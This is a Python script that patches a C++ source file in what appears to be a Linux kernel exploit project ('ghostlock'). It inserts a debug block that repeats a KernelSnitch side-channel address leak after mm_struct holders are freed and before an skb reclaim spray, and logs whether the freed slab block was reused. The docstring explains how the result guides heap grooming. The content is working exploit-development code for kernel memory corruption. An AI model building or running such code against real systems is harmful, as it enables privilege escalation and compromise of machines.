"""GLK_DOUBLE_LEAK: after every mm holder is released and before the reclaim
send, run KernelSnitch a second time and log which block/slot it reports.

If the second leak lands in the same block as the first one, the block is free
and the skb simply did not take it (fix = steer the allocation).  If it moves to
a different block, the freed block was already taken by something else (fix =
close the window).  Two completely different bugs.
"""
import io

P = r"ghostlock-app\src\core\support\util.cpp"
s = io.open(P, encoding="utf-8").read()

ANCHOR = """        for (int32_t i = 0; i < kernel::SKB_RECLAIM_SENDS; i++) {"""
assert ANCHOR in s, "reclaim loop anchor missing"

BLOCK = """        if (std::getenv("GLK_DOUBLE_LEAK") != nullptr) {
            kernelsnitch::KernelSnitchOwner snitch2 = kernelsnitch::KernelSnitchOwner::create(
                session::g_exploit_session.profile.mm_struct_stride(kernel::MM_STRUCT_SZ),
                kernel::MM_ORDER, static_cast<size_t>(cpu_count),
                ghostlock::profile::kernelsnitch_collisions(), 0,
                static_cast<size_t>(config::runtime_config_snapshot().main_cpu));
            if (snitch2.valid()) {
                ks = snitch2.get();
                const pid_t probe = clone_leak_child();
                (void) waitpid(probe, nullptr, 0);
                if (snitch2.has_collisions()) {
                    (void) snitch2.scan();
                    const size_t again = snitch2.result();
                    if (again != static_cast<size_t>(-1)) {
                        const uintptr_t again_base = again & ~(kernel::ORDER3_SIZE - 1);
                        const size_t mm_sz =
                                session::g_exploit_session.profile.mm_struct_stride(
                                        kernel::MM_STRUCT_SZ);
                        pr_info("second leak: %#zx base=%#zx (first base=%#zx) slot=%zu "
                                "same_block=%d\\n", again,
                                static_cast<size_t>(again_base), static_cast<size_t>(base),
                                mm_sz ? static_cast<size_t>((again - again_base) / mm_sz) : 0,
                                again_base == base ? 1 : 0);
                    } else {
                        pr_warning("second leak: not found (block may already be reused)\\n");
                    }
                } else {
                    pr_warning("second leak: no collisions\\n");
                }
                ks = nullptr;
            }
            snitch2.reset();
        }
        for (int32_t i = 0; i < kernel::SKB_RECLAIM_SENDS; i++) {"""

s = s.replace(ANCHOR, BLOCK, 1)
io.open(P, "w", encoding="utf-8", newline="\n").write(s)
print("patched")
